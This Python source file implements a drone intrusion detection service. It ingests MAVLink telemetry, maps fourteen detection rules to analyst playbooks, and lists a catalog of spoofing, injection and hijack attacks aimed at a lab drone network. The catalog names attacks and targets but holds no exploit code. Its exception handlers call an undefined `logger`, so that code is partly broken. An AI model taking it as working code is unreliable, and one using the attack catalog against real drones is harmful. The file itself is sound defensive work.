"""
AERO-SHIELD IDS Service

Thin service/orchestration wrapper around the CANONICAL Path A ``IDSEngine``.

Authoritative detection for EVERY API request flows through one pipeline:

    IDSService -> IDSEngine.process_event
                    -> Normalizer / state update
                    -> L0-L3 detectors (incl. cyber-physical L2)
                    -> RiskFusionEngine
                    -> AlertGenerator

This service retains the API-facing lifecycle (start/stop monitoring,
simulation, alert storage, serialization) and adapts REST payloads to the
canonical ``UAVEvent``. It does NOT independently execute the legacy Path B
components (``RuleEngine``, ``CyberPhysicalEngine``, ``DynamicRiskScore``);
those remain importable in ``src.detection`` / ``src.alerting`` for
compatibility and auditability but are not constructed or run here.
"""

import csv
import io
import json
import socket
import subprocess
import threading
import time
from collections import deque
from dataclasses import asdict
from typing import List, Dict, Optional

from src.models import UAVEvent, SecurityAlert
from src.engine import IDSEngine
from src.detection.specs import RULE_SPECS
from src.core.wireshark_inspector import (
    WiresharkMavlinkInspector,
    encode_synthetic_packet,
    ensure_lua_dissector,
)
from src.core.dvd_solutions import get_dvd_solution_metadata
from src.core.db import PlatformDB
from src.assessment.scanner import VulnerabilityAssessmentService
from src.flight import FlightLifecycleManager
from src.forensics.evidence_store import ForensicEvidenceStore
from src.incidents.manager import IncidentManager
from src.ingestion.dvd_service_client import DVDServiceClient
from src.ingestion.mavlink_listener import MAVLinkListener
from src.ingestion.tshark_stream import TSharkLiveStream
from src.alerting.forensic_capture import ForensicCapture
from src.api.schemas import EventIngestRequest, event_from_request
from src.scenarios.benign_scenarios import NormalFlight
from src.scenarios.gps_spoofing import GPSSpoofAbrupt, GPSSpoofGradual
from src.scenarios.command_injection import CommandInjectionAlt, CommandInjectionMode
from src.scenarios.communication import MAVLinkAnomaly
from src.scenarios.telemetry import TelemetryManipulation
from src.scenarios.denial_of_service import DOSGap, DOSFlood
from src.scenarios.integrity import FirmwareTamper, ConfigTamper
from src.scenarios.mission_deviation import MissionDeviation


VALID_TRIAGE_STATUSES = ("OPEN", "INVESTIGATING", "RESOLVED", "FALSE_POSITIVE")

SEVERITY_RANK = {"LOW": 1, "MEDIUM": 2, "HIGH": 3, "CRITICAL": 4}

RULE_SOC_META: Dict[str, Dict[str, str]] = {
    "R001": {
        "tactic": "Navigation Spoofing",
        "technique": "UAV-T0101 · Abrupt GPS Position Jump",
        "playbook": "Cross-check GPS position against IMU/baro; verify RF noise floor and switch to EKF dead-reckoning / manual control.",
    },
    "R002": {
        "tactic": "Navigation Spoofing",
        "technique": "UAV-T0102 · Kinematic Velocity Violation",
        "playbook": "Compare groundspeed vs airspeed and flight-phase limits; inspect GCS/FC velocity telemetry integrity.",
    },
    "R003": {
        "tactic": "Navigation Spoofing",
        "technique": "UAV-T0103 · Impossible Climb/Descent Rate",
        "playbook": "Validate barometric altitude and vertical accel; check for free-fall event vs telemetry falsification.",
    },
    "R004": {
        "tactic": "Initial Access / Rogue Node",
        "technique": "UAV-T0201 · Unauthorized MAVLink System/Component ID",
        "playbook": "Identify rogue sysid/compid source on UDP/Wi-Fi link; isolate rogue GCS or enable MAVLink 2 signing.",
    },
    "R005": {
        "tactic": "Denial of Service",
        "technique": "UAV-T0301 · MAVLink Message Flood",
        "playbook": "Inspect link traffic rate and source IP/sysid; rate-limit or block flooding peer.",
    },
    "R006": {
        "tactic": "Command & Control",
        "technique": "UAV-T0401 · Unauthorized Flight Mode Transition",
        "playbook": "Confirm mode command with pilot/GCS logs; check for injected SET_MODE / DO_SET_MODE packets.",
    },
    "R007": {
        "tactic": "Telemetry Manipulation",
        "technique": "UAV-T0501 · Battery Telemetry Anomaly",
        "playbook": "Verify power-module voltage vs SYS_STATUS; inspect for spoofed battery failsafe triggers.",
    },
    "R008": {
        "tactic": "Command & Control",
        "technique": "UAV-T0402 · Sensitive Configuration Command",
        "playbook": "Audit COMMAND_LONG/COMMAND_ACK ID against authorized GCS session; revert unauthorized parameter/mission commands.",
    },
    "R009": {
        "tactic": "Cyber-Physical Evasion",
        "technique": "UAV-T0104 · GPS vs IMU/Baro/Velocity Disagreement",
        "playbook": "Inspect EKF innovations and baro-vs-GPS delta; suspect gradual GPS spoofing or sensor tampering.",
    },
    "R010": {
        "tactic": "Telemetry Manipulation",
        "technique": "UAV-T0502 · Source Clock Regression / Replay",
        "playbook": "Check for packet replay or out-of-order injection via time_boot_ms regression.",
    },
    "R011": {
        "tactic": "Telemetry / GPS Denial",
        "technique": "UAV-T0302 · Sensor Range or GPS Fix Degradation",
        "playbook": "Verify GNSS jamming/spoofing indicators (fix_type < 3, satellites < 6) or impossible altitude.",
    },
    "R012": {
        "tactic": "Denial of Service",
        "technique": "UAV-T0303 · Telemetry Link Dropout",
        "playbook": "Check RF/Wi-Fi link stability, deauth frames, or companion-computer mavlink-routerd process health.",
    },
    "R013": {
        "tactic": "Mission Hijacking",
        "technique": "UAV-T0601 · Off-Plan Mission Deviation",
        "playbook": "Verify active waypoint upload against approved flight plan; command RTL/LOITER if unauthorized.",
    },
    "R014": {
        "tactic": "Persistence / Integrity Tampering",
        "technique": "UAV-T0701 · Critical Flight-Controller Parameter Change",
        "playbook": "Compare PARAM_VALUE against baseline (FENCE_ENABLE, RTL_ALT, etc.); restore safe parameter values immediately.",
    },
}


KNOWN_HOST_LABELS: Dict[str, str] = {
    "10.13.0.1": "dvd-bridge-gateway",
    "10.13.0.2": "dvd-flight-controller",
    "10.13.0.3": "dvd-companion-computer",
    "10.13.0.4": "dvd-ground-control-station",
    "10.13.0.5": "dvd-simulator",
    "172.17.0.1": "docker-host-gateway",
    "127.0.0.1": "localhost-attacker",
}

DVD_ATTACK_CATALOG: List[Dict[str, str]] = [
    {"id": "dvd-gps-spoof-jump", "name": "GPS Position Jump Spoofing", "rule_id": "R001", "tactic": "Navigation Spoofing", "origin": "simulator (10.13.0.5)", "container": "simulator", "target": "udp:10.13.0.1:14550"},
    {"id": "dvd-velocity-spoof", "name": "Kinematic Velocity Spoofing", "rule_id": "R002", "tactic": "Navigation Spoofing", "origin": "simulator (10.13.0.5)", "container": "simulator", "target": "udp:10.13.0.1:14550"},
    {"id": "dvd-climb-spoof", "name": "Impossible Climb-Rate Injection", "rule_id": "R003", "tactic": "Navigation Spoofing", "origin": "simulator (10.13.0.5)", "container": "simulator", "target": "udp:10.13.0.1:14550"},
    {"id": "dvd-rogue-node", "name": "Rogue GCS / Unknown SysID Injection", "rule_id": "R004", "tactic": "Initial Access / Rogue Node", "origin": "ground-control-station (10.13.0.4)", "container": "ground-control-station", "target": "udp:10.13.0.1:14550"},
    {"id": "dvd-mavlink-flood", "name": "MAVLink Link Flooding (DoS)", "rule_id": "R005", "tactic": "Denial of Service", "origin": "simulator (10.13.0.5)", "container": "simulator", "target": "udp:10.13.0.1:14550"},
    {"id": "dvd-mode-injection", "name": "Flight Mode Injection (GUIDED->RTL)", "rule_id": "R006", "tactic": "Command & Control", "origin": "ground-control-station (10.13.0.4)", "container": "ground-control-station", "target": "tcp:10.13.0.3:5760"},
    {"id": "dvd-battery-spoof", "name": "Battery Voltage Spoofing", "rule_id": "R007", "tactic": "Telemetry Manipulation", "origin": "simulator (10.13.0.5)", "container": "simulator", "target": "udp:10.13.0.1:14550"},
    {"id": "dvd-rth-override", "name": "Return-to-Home Override (CMD 179)", "rule_id": "R008", "tactic": "Command & Control", "origin": "ground-control-station (10.13.0.4)", "container": "ground-control-station", "target": "tcp:10.13.0.3:5760"},
    {"id": "dvd-cyber-physical-spoof", "name": "GPS vs Baro/Velocity Disagreement", "rule_id": "R009", "tactic": "Cyber-Physical Evasion", "origin": "simulator (10.13.0.5)", "container": "simulator", "target": "udp:10.13.0.1:14550"},
    {"id": "dvd-clock-replay", "name": "Source Clock Regression / Replay", "rule_id": "R010", "tactic": "Telemetry Manipulation", "origin": "ground-control-station (10.13.0.4)", "container": "ground-control-station", "target": "udp:10.13.0.1:14550"},
    {"id": "dvd-gps-jamming", "name": "GNSS Jamming / Fix Degradation", "rule_id": "R011", "tactic": "Telemetry / GPS Denial", "origin": "simulator (10.13.0.5)", "container": "simulator", "target": "udp:10.13.0.1:14550"},
    {"id": "dvd-dos-gap", "name": "Telemetry Link Dropout (DoS Gap)", "rule_id": "R012", "tactic": "Denial of Service", "origin": "companion-computer (10.13.0.3)", "container": "companion-computer", "target": "mavlink-routerd"},
    {"id": "dvd-mission-hijack", "name": "Waypoint Injection / Mission Hijack", "rule_id": "R013", "tactic": "Mission Hijacking", "origin": "ground-control-station (10.13.0.4)", "container": "ground-control-station", "target": "udp:10.13.0.1:14550"},
    {"id": "dvd-param-tamper", "name": "Critical Parameter Tampering (FENCE_ENABLE)", "rule_id": "R014", "tactic": "Persistence / Integrity Tampering", "origin": "ground-control-station (10.13.0.4)", "container": "ground-control-station", "target": "tcp:10.13.0.3:5760"},
]


class IDSService:
    """API-facing service. Detection authority is the canonical engine."""

    def __init__(self, engine: Optional[IDSEngine] = None):
        """Initialize IDS service around a canonical engine."""
        self.engine = engine or IDSEngine()
        self.forensic_capture: Optional[ForensicCapture] = None
        self.listener: Optional[MAVLinkListener] = None
        self.is_running = False
        self.alerts: List[SecurityAlert] = []
        self.message_count = 0

        # Telemetry tracker — captures latest vehicle state from live events
        self.telemetry = {
            "flight_mode": "UNKNOWN",
            "armed": False,
            # Vehicle position from GLOBAL_POSITION_INT only; alt is AMSL (m).
            "position": None,       # {"lat": float, "lon": float, "alt": float}
            "relative_alt": None,   # m above home (GLOBAL_POSITION_INT.relative_alt)
            "velocity": None,       # NED m/s from GLOBAL_POSITION_INT vx/vy/vz
            "groundspeed": None,    # m/s, VFR_HUD.groundspeed
            "airspeed": None,       # m/s, VFR_HUD.airspeed
            "climb_rate": None,     # m/s, VFR_HUD.climb (positive up)
            "heading": None,        # degrees
            "gps_quality": None,    # {"fix_type": int, "satellites": int, "hdop": float}
            "battery": None,        # {"voltage": float, "current": float, "remaining": int}
            "attitude": None,       # {"roll": float, "pitch": float, "yaw": float}
            "mission_state": None,  # "WP<seq>" from MISSION_CURRENT; None until seen
            "current_waypoint": None,  # MISSION_CURRENT.seq
            "home": None,           # HOME_POSITION {"lat", "lon", "alt" AMSL}
            "system_id": None,
            "component_id": None,
            "last_heartbeat_time": 0.0,
            "last_position_time": 0.0,
            "last_event_time": 0.0,
        }

        # Bounded event buffer for dashboard polling
        self.event_buffer: List[dict] = []
        self.event_buffer_max = 200

        # Listener uptime tracking
        self.listener_start_time: Optional[float] = None
        self.connection_string: Optional[str] = None
        self._recent_event_wall_times: deque = deque()
        self._lock = threading.Lock()

        # Acknowledged alert IDs and SOC triage state
        self.acknowledged_alerts: set = set()
        self.alert_triage: Dict[str, dict] = {}
        self.alert_forensics: Dict[str, dict] = {}
        self.source_ip_stats: Dict[str, dict] = {}
        self.mavproxy_tap = None
        self.wireshark = WiresharkMavlinkInspector()
        self.dvd_client = DVDServiceClient()
        self.db = PlatformDB()
        self.assessment = VulnerabilityAssessmentService(self.db)
        self.incidents_mgr = IncidentManager(self.db)
        self.forensics = ForensicEvidenceStore(self.db)
        self.flight_lifecycle = FlightLifecycleManager(self.db, drone_id="UAV-01")
        self.auto_forensics_on_live = True
        self.tshark_stream: Optional[TSharkLiveStream] = None
        self.realtime_logs: deque = deque(maxlen=500)
        self.realtime_alert_logs: deque = deque(maxlen=250)
        self._realtime_log_seq: int = 0
        self._tshark_tap_raw_pending: Optional[bytes] = None
        self._state_version: int = 0
        self._alert_version: int = 0
        self._incidents_cache: Optional[tuple] = None
        self._dvd_status_cache: Optional[tuple] = None

    # -- lifecycle -----------------------------------------------------------

    def start_monitoring(self, connection_string: str, drone_id: str = "UAV-01",
                         restart: bool = False) -> dict:
        """Start monitoring a drone (listener -> canonical _process_event)."""
        if self.tshark_stream and self.tshark_stream.is_running:
            if not restart and self.connection_string == connection_string:
                return {"status": "already_running", "connection": self.connection_string}
            self.stop_tshark_capture()

        if self.is_running:
            if not restart:
                return {"status": "already_running", "connection": self.connection_string}
            self.stop_monitoring(drone_id)

        dst_port = 14550
        try:
            maybe_port = str(connection_string).rsplit(":", 1)[-1]
            if maybe_port.isdigit():
                dst_port = int(maybe_port)
        except Exception:
            pass

        self.listener = MAVLinkListener(connection_string, drone_id)
        self.listener.register_callback(self._process_event)
        self.listener.register_raw_packet_callback(
            lambda ts, sip, sport, raw, mtype, sid, cid: self.wireshark.record_packet(
                ts, sip, sport, dst_port, raw, mtype, sid, cid
            )
        )
        self.forensic_capture = ForensicCapture(f"run_{int(time.time())}")

        self.listener.start()
        self.is_running = True
        self.connection_string = connection_string
        self.listener_start_time = time.time()

        return {"status": "started", "connection": connection_string}

    def stop_monitoring(self, drone_id: str = "UAV-01") -> dict:
        """Stop monitoring."""
        if self.tshark_stream and self.tshark_stream.is_running:
            self.tshark_stream.stop()
        if self.listener:
            self.listener.stop()

        self.is_running = False

        if self.forensic_capture:
            self.forensic_capture.save_run()

        return {"status": "stopped", "alerts_generated": len(self.alerts)}

    def start_tshark_capture(self, drone_id: str = "UAV-01", prefer_bridge: bool = True) -> dict:
        """Start live wire-level Wireshark/TShark IDS capture against independent DVD."""
        if self.listener and getattr(self.listener, "connected", False):
            self.listener.stop()
        if self.mavproxy_tap is not None and self.mavproxy_tap.is_running:
            self.mavproxy_tap.stop()

        net_info = self.dvd_client.discover_network(force=True)
        bridge_iface = net_info.get("bridge_interface")
        docker_image = net_info.get("capture_image")
        bridge_ip = net_info.get("gateway") or "10.13.0.1"

        if self.tshark_stream and self.tshark_stream.is_running:
            self.tshark_stream.stop()

        def _on_wire(ts, sip, sport, raw, mtype, sid, cid):
            self._tshark_tap_raw_pending = raw
            self.wireshark.record_packet(ts, sip, sport, 14550, raw, mtype, sid, cid)

        def _on_tap(mtype, data, ts):
            # Suppress idle flight-plot flooding; only record sensor waveforms during an active flight session.
            if not self.flight_lifecycle.is_session_active():
                self._tshark_tap_raw_pending = None
                return
            tap = self.get_mavproxy_tap()
            raw = self._tshark_tap_raw_pending
            self._tshark_tap_raw_pending = None
            tap.ingest_normalized(mtype, data, timestamp=ts, raw_mav=raw)

        self.tshark_stream = TSharkLiveStream(
            drone_id=drone_id,
            bridge_iface=bridge_iface,
            docker_image=docker_image,
            bridge_ip=bridge_ip,
            on_event=self._process_event,
            on_wire_packet=_on_wire,
            on_tap_message=_on_tap,
            on_telemetry_only=self._record_wire_only_log,
        )
        if self.forensic_capture is None:
            self.forensic_capture = ForensicCapture(f"run_{int(time.time())}")

        status = self.tshark_stream.start(prefer_bridge=prefer_bridge)
        if status.get("is_running"):
            self.is_running = True
            self.listener_start_time = time.time()
            self.connection_string = (
                f"tshark://{status['bridge_interface']}"
                if status.get("mode") == "docker-bridge"
                else f"tshark://udp:{','.join(str(p) for p in status.get('bound_udp_ports', []))}"
            )
            self._dvd_status_cache = None
        return status

    def stop_tshark_capture(self) -> dict:
        """Stop live wire-level TShark capture."""
        if not self.tshark_stream:
            return {"is_running": False, "mode": "stopped"}
        res = self.tshark_stream.stop()
        if not (self.listener and getattr(self.listener, "connected", False)):
            self.is_running = False
        return res

    def get_capture_status(self) -> dict:
        """Return live TShark capture and independent DVD network discovery status."""
        if self.tshark_stream:
            cap = self.tshark_stream.get_status()
        else:
            cap = {
                "is_running": False,
                "mode": "stopped",
                "bridge_interface": None,
                "docker_image": None,
                "bound_udp_ports": [],
                "packets_captured": 0,
                "frames_dissected": 0,
                "frames_deduped": 0,
                "events_emitted": 0,
                "dissect_rate_pps": 0.0,
                "proto_counts": {},
                "last_packet_time": None,
                "last_error": None,
            }
        cap["active_source"] = self.connection_string
        cap["dvd_network"] = self.dvd_client.discover_network()
        return cap

    def _effective_flight_phase(self) -> str:
        """Return 'IDLE' when FC heartbeat confirms disarmed idle; else engine phase."""
        fl = getattr(self, "flight_lifecycle", None)
        if fl is not None:
            snap = fl.get_state_snapshot(self.telemetry)
            if (
                snap.get("state") == "IDLE"
                and not snap.get("armed")
                and snap.get("heartbeat_age_s") is not None
            ):
                return "IDLE"
        return self.engine.level3.get_flight_phase()

    def get_status(self, drone_id: str = "UAV-01") -> dict:
        """Get monitoring status (canonical flight phase)."""
        listener_stats = self.listener.get_stats() if self.listener else {}
        capture_stats = self.get_capture_status()
        active = self.is_running or bool(capture_stats.get("is_running"))

        return {
            "is_running": active,
            "drone_id": drone_id,
            "message_count": self.message_count,
            "alert_count": len(self.alerts),
            "flight_state": self._effective_flight_phase(),
            "listener_stats": listener_stats,
            "capture": capture_stats,
            "telemetry": self.get_telemetry(),
            "listener_uptime": self.get_listener_uptime(),
        }

    def get_alerts(self, drone_id: Optional[str] = None, limit: int = 100) -> List[dict]:
        """Get stored canonical alerts."""
        alerts = self.alerts
        if drone_id:
            alerts = [a for a in alerts if a.drone_id == drone_id]

        return [asdict(a) for a in alerts[-limit:]]

    def get_risk_score(self, drone_id: str) -> dict:
        """Canonical risk from RiskFusionEngine (no independent risk model).

        ``DynamicRiskScore`` (Path B) is not used. ``contributing_factors``
        had no canonical equivalent and is intentionally not fabricated.
        """
        current = float(self.engine.fusion.current_risk)
        explanation = self.engine.fusion.get_explanation()
        return {
            "drone_id": drone_id,
            "score": round(current, 1),
            "level": self.engine.fusion._get_risk_level(current),
            "recommendation": "",
            "source": "RiskFusionEngine",
            "formula_version": explanation.get("formula_version", "2.0"),
            "explanation": explanation,
            "total_alerts": len(self.alerts),
        }

    def list_scenarios(self) -> List[dict]:
        """List available scenarios (contract IDs)."""
        return [
            {"id": "S00", "name": "Normal Flight", "type": "benign"},
            {"id": "S01", "name": "GPS Spoof (Abrupt)", "type": "attack"},
            {"id": "S02", "name": "Command Injection (Mode)", "type": "attack"},
            {"id": "S03", "name": "MAVLink Anomaly", "type": "attack"},
            {"id": "S04", "name": "Telemetry Manipulation", "type": "attack"},
            {"id": "S05", "name": "GPS Spoof (Gradual)", "type": "attack"},
            {"id": "S06", "name": "Command Injection (Alt)", "type": "attack"},
            {"id": "S07", "name": "DoS (Communication Loss)", "type": "attack"},
            {"id": "S08", "name": "DoS (Message Flood)", "type": "attack"},
            {"id": "S09", "name": "Firmware Tampering", "type": "attack"},
            {"id": "S10", "name": "Config Tampering", "type": "attack"},
            {"id": "S11", "name": "Mission Deviation", "type": "attack"},
        ]

    def run_simulation(self, scenario: str, drone_id: str = "UAV-01") -> dict:
        """Run a scenario through the canonical engine, then report."""
        scenario_map = {
            "S00": NormalFlight,
            "S01": GPSSpoofAbrupt,
            "S02": CommandInjectionMode,
            "S03": MAVLinkAnomaly,
            "S04": TelemetryManipulation,
            "S05": GPSSpoofGradual,
            "S06": CommandInjectionAlt,
            "S07": DOSGap,
            "S08": DOSFlood,
            "S09": FirmwareTamper,
            "S10": ConfigTamper,
            "S11": MissionDeviation,
        }

        scenario_class = scenario_map.get(scenario)
        if not scenario_class:
            return {"error": f"Unknown scenario: {scenario}"}

        scenario_obj = scenario_class(drone_id=drone_id)
        events = scenario_obj.generate_events()

        # Each simulation is a deterministic standalone run of the canonical
        # pipeline (fresh engine state, matching benchmark semantics).
        self.engine.reset()

        alerts = []
        for event in events:
            alerts.extend(self._process_event(event))

        ground_truth = scenario_obj.get_ground_truth()

        return {
            "scenario": scenario,
            "events_generated": len(events),
            "alerts_generated": len(alerts),
            "expected_alerts": scenario_obj.get_expected_alerts(),
            "ground_truth": ground_truth.to_dict(),
        }

    # -- canonical ingestion -------------------------------------------------

    def process_payload(self, payload: dict) -> UAVEvent:
        """Adapter: validated REST payload -> canonical UAVEvent."""
        request = EventIngestRequest.model_validate(payload)
        return event_from_request(request)

    def ingest_event(self, payload: dict) -> dict:
        """REST payload -> canonical UAVEvent -> IDSEngine -> detection output."""
        event = self.process_payload(payload)
        alerts = self._process_event(event)
        return self._canonical_response(event, alerts)

    def _process_event(self, event: UAVEvent) -> List[SecurityAlert]:
        """
        Route ONE event through the canonical Path A pipeline.

        Returns the canonical SecurityAlerts produced by IDSEngine. Never
        calls Path B rule engines.
        """
        self.message_count += 1
        now_wall = time.time()
        with self._lock:
            self._recent_event_wall_times.append(now_wall)
            cutoff = now_wall - 10.0
            while self._recent_event_wall_times and self._recent_event_wall_times[0] < cutoff:
                self._recent_event_wall_times.popleft()
            self._state_version += 1

        # Update telemetry tracker
        self._update_telemetry(event)

        # Resolve packet source IP/port from TShark / MAVLink listener metadata
        payload = event.raw_payload or {}
        src_ip = payload.get("_source_ip") or (getattr(self.listener, "last_source_ip", None) if self.listener else None) or "127.0.0.1"
        src_port = payload.get("_source_port") or (getattr(self.listener, "last_source_port", None) if self.listener else None) or 0
        src_host = self.dvd_client.resolve_host_label(str(src_ip)) or KNOWN_HOST_LABELS.get(str(src_ip), "external-host")

        # Event-driven Flight Lifecycle transition & gated telemetry collection
        # (Security detection below remains 100% active even while IDLE.)
        active_flight_sid = self.flight_lifecycle.on_event(
            event,
            self.telemetry,
            source_ip=str(src_ip),
            now=event.timestamp,
        )

        with self._lock:
            ip_rec = self.source_ip_stats.get(src_ip)
            if ip_rec is None:
                ip_rec = {
                    "ip": str(src_ip),
                    "host": src_host,
                    "ports": set(),
                    "packet_count": 0,
                    "alert_count": 0,
                    "rules_triggered": set(),
                    "first_seen": now_wall,
                    "last_seen": now_wall,
                    "last_sysid": event.system_id,
                }
                self.source_ip_stats[str(src_ip)] = ip_rec
            ip_rec["packet_count"] += 1
            ip_rec["last_seen"] = now_wall
            ip_rec["last_sysid"] = event.system_id
            if src_port:
                ip_rec["ports"].add(int(src_port))

        self.telemetry["last_source_ip"] = str(src_ip)
        self.telemetry["last_source_port"] = int(src_port or 0)
        self.telemetry["last_source_host"] = src_host

        # Buffer event for dashboard polling
        self._buffer_event(event, source_ip=str(src_ip), source_port=int(src_port or 0), source_host=src_host)

        if self.forensic_capture:
            self.forensic_capture.capture_event(event)

        alerts = self.engine.process_event(event)
        eval_by_rule = {ev.rule_id: ev for ev in self.engine.last_evaluations}
        clean_payload = {
            k: v for k, v in (event.raw_payload or {}).items()
            if not str(k).startswith("_")
        }
        event_snapshot = {
            "event_id": event.event_id,
            "timestamp": event.timestamp,
            "event_type": event.event_type,
            "message_type": event.message_type or event.event_type,
            "source": event.source,
            "source_ip": str(src_ip),
            "source_port": int(src_port or 0),
            "source_host": src_host,
            "system_id": event.system_id,
            "component_id": event.component_id,
            "flight_mode": event.flight_mode,
            "armed": event.armed,
            "position": dict(event.position) if event.position else None,
            "velocity": dict(event.velocity) if event.velocity else None,
            "heading": event.heading,
            "gps_quality": dict(event.gps_quality) if event.gps_quality else None,
            "battery": dict(event.battery) if event.battery else None,
            "attitude": dict(event.attitude) if event.attitude else None,
            "mission_state": event.mission_state,
            "command": dict(event.command) if event.command else None,
            "raw_payload": clean_payload,
        }

        tshark_active = bool(self.tshark_stream and self.tshark_stream.is_running and payload.get("_via") == "tshark")
        if not tshark_active and (self.listener is None or not getattr(self.listener, "connected", False)):
            raw_pkt, mtype_pkt = encode_synthetic_packet(event_snapshot)
            self.wireshark.record_packet(
                now_wall,
                str(src_ip),
                int(src_port or 0),
                14550,
                raw_pkt,
                mtype_pkt,
                int(event.system_id or 1),
                int(event.component_id or 1),
            )

        for alert in alerts:
            alert.supporting_data["source_ip"] = str(src_ip)
            alert.supporting_data["source_port"] = int(src_port or 0)
            alert.supporting_data["source_host"] = src_host
            alert.supporting_data["flight_session_id"] = active_flight_sid
            src_label = f"Source IP: {src_ip}:{src_port} ({src_host})" if src_port else f"Source IP: {src_ip} ({src_host})"
            if src_label not in alert.indicators:
                alert.indicators = ([src_label] + list(alert.indicators))[:10]

            with self._lock:
                ip_rec = self.source_ip_stats.get(str(src_ip))
                if ip_rec is not None:
                    ip_rec["alert_count"] += 1
                    ip_rec["rules_triggered"].add(alert.rule_id)

            ev = eval_by_rule.get(alert.rule_id)
            self.alert_forensics[alert.alert_id] = {
                "event": event_snapshot,
                "reason_codes": list(ev.reason_codes) if ev else [],
                "supporting_features": dict(ev.supporting_features) if ev else {},
                "detector_evidence": dict(ev.evidence) if ev else {},
                "flight_session_id": active_flight_sid,
            }

            if self.forensic_capture:
                self.forensic_capture.capture_alert(alert)
            ev_id: Optional[str] = None
            if self.is_running and self.auto_forensics_on_live:
                try:
                    compact_trigger = None
                    if isinstance(event_snapshot, dict):
                        compact_trigger = {
                            k: event_snapshot.get(k)
                            for k in (
                                "event_id", "timestamp", "event_type", "message_type",
                                "source_ip", "source_port", "source_host",
                                "system_id", "component_id", "flight_mode", "armed",
                                "position", "velocity", "battery", "gps_quality",
                                "attitude", "command",
                            )
                            if event_snapshot.get(k) is not None
                        }
                    ev_rec = self.forensics.record_evidence(
                        artifact_type="ALERT",
                        source=f"ids:{alert.rule_id}",
                        summary=f"[{alert.severity}] {alert.rule_id}: {alert.description[:140]}",
                        payload={
                            "alert_id": alert.alert_id,
                            "rule_id": alert.rule_id,
                            "category": alert.category,
                            "severity": alert.severity,
                            "confidence": alert.confidence,
                            "description": alert.description,
                            "detection_latency_ms": float(alert.detection_latency_ms or 0.0),
                            "supporting_data": alert.supporting_data,
                            "reason_codes": list(ev.reason_codes) if ev else [],
                            "supporting_features": dict(ev.supporting_features) if ev else {},
                            "trigger_event": compact_trigger,
                            "flight_session_id": active_flight_sid,
                        },
                        provenance={
                            "src_ip": str(src_ip),
                            "src_port": int(src_port or 0),
                            "src_host": src_host,
                            "drone_id": alert.drone_id,
                            "flight_session_id": active_flight_sid,
                            "collector": "IDSService",
                        },
                        incident_ids=[f"INC-{alert.drone_id}-{alert.rule_id}"],
                        actor="ids-engine",
                        actor_role="system",
                        write_vault_file=False,
                        flight_session_id=active_flight_sid,
                    )
                    ev_id = ev_rec.get("evidence_id")
                    if ev_id and alert.alert_id in self.alert_forensics:
                        self.alert_forensics[alert.alert_id]["evidence_id"] = ev_id
                except Exception as exc:
                    logger.warning("Failed to persist alert evidence in forensics vault: %s", exc)
            try:
                self.flight_lifecycle.record_security_alert(
                    alert,
                    source_ip=str(src_ip),
                    risk_score=float(alert.supporting_data.get("risk_score") or 0.0),
                    evidence_id=ev_id,
                    system_id=event.system_id,
                    telemetry=event_snapshot if active_flight_sid else None,
                )
            except Exception as exc:
                logger.warning("Failed to record lifecycle security alert: %s", exc)
            self.alerts.append(alert)
            self._alert_version += 1
            self.alert_triage.setdefault(
                alert.alert_id,
                {
                    "status": "OPEN",
                    "analyst": None,
                    "updated_at": alert.timestamp,
                    "notes": [],
                },
            )
            if len(self.alerts) > 2500:
                evicted = self.alerts[:500]
                del self.alerts[:500]
                for old_a in evicted:
                    self.alert_triage.pop(old_a.alert_id, None)
                    self.alert_forensics.pop(old_a.alert_id, None)
                    self.acknowledged_alerts.discard(old_a.alert_id)

        self._append_realtime_log(event, payload, str(src_ip), int(src_port or 0), src_host, alerts)
        return alerts

    @staticmethod
    def _format_log_summary(event: UAVEvent, payload: dict) -> str:
        etype = event.event_type or event.message_type or "UNKNOWN"
        if etype == "HEARTBEAT":
            return f"mode={event.flight_mode} armed={bool(event.armed)}"
        if etype == "GPS_POSITION" and event.position:
            lat = event.position.get("lat", 0.0)
            lon = event.position.get("lon", 0.0)
            alt = event.position.get("alt", 0.0)
            return f"lat={lat:.5f} lon={lon:.5f} alt={alt:.1f}m"
        if etype == "GPS_QUALITY" and event.gps_quality:
            gq = event.gps_quality
            return f"fix={gq.get('fix_type', 0)} sats={gq.get('satellites', 0)} hdop={gq.get('hdop', 0)}"
        if etype == "BATTERY" and event.battery:
            b = event.battery
            return f"V={b.get('voltage', 0):.2f}V rem={b.get('remaining', 0)}%"
        if etype == "ATTITUDE" and event.attitude:
            a = event.attitude
            return f"roll={a.get('roll', 0):.2f} pitch={a.get('pitch', 0):.2f} yaw={a.get('yaw', 0):.2f}"
        if etype == "VFR_HUD":
            return f"gs={payload.get('groundspeed', 0):.1f}m/s alt={payload.get('alt', 0):.1f}m thr={payload.get('throttle', 0)}%"
        if etype in ("COMMAND", "COMMAND_ACK") and event.command:
            return f"cmd={event.command.get('command', 0)} p1={event.command.get('param1', event.command.get('result', ''))}"
        if etype in ("PARAM_VALUE", "PARAM_SET"):
            return f"{payload.get('param_name', '?')}={payload.get('param_value', '')}"
        if etype == "MISSION_ITEM" and event.position:
            return f"wp#{payload.get('waypoint_seq', 0)} ({event.position.get('lat', 0):.5f}, {event.position.get('lon', 0):.5f})"
        if etype == "STATUSTEXT":
            return str(payload.get("text") or "")[:96]
        return f"msg={event.message_type or etype}"

    def _append_realtime_log(
        self,
        event: UAVEvent,
        payload: dict,
        src_ip: str,
        src_port: int,
        src_host: str,
        alerts: List[SecurityAlert],
    ) -> None:
        alert_ids = [a.alert_id for a in alerts]
        rule_ids = [a.rule_id for a in alerts]
        highest_sev = None
        if alerts:
            highest_sev = max(alerts, key=lambda a: SEVERITY_RANK.get(a.severity, 0)).severity
        clean_fields = {
            k: v for k, v in payload.items()
            if not str(k).startswith("_")
        }
        with self._lock:
            self._realtime_log_seq += 1
            entry = {
                "seq": self._realtime_log_seq,
                "ts": event.timestamp,
                "source": event.source,
                "src_ip": src_ip,
                "src_port": src_port,
                "dst_ip": str(payload.get("_dst_ip") or "10.13.0.1"),
                "dst_port": int(payload.get("_dst_port") or 14550),
                "src_host": src_host,
                "proto": str(payload.get("_proto") or "UDP"),
                "magic": str(payload.get("_magic") or "0xfd"),
                "msgid": payload.get("_msgid"),
                "msg_seq": payload.get("_seq"),
                "raw_len": int(payload.get("_raw_len") or 0),
                "sysid": int(event.system_id or 0),
                "compid": int(event.component_id or 0),
                "msg_type": event.message_type or event.event_type,
                "event_type": event.event_type,
                "summary": self._format_log_summary(event, payload),
                "alert_ids": alert_ids,
                "alert_rule_ids": rule_ids,
                "highest_severity": highest_sev,
                "fields": clean_fields,
            }
            self.realtime_logs.append(entry)
            if rule_ids:
                self.realtime_alert_logs.append(entry)

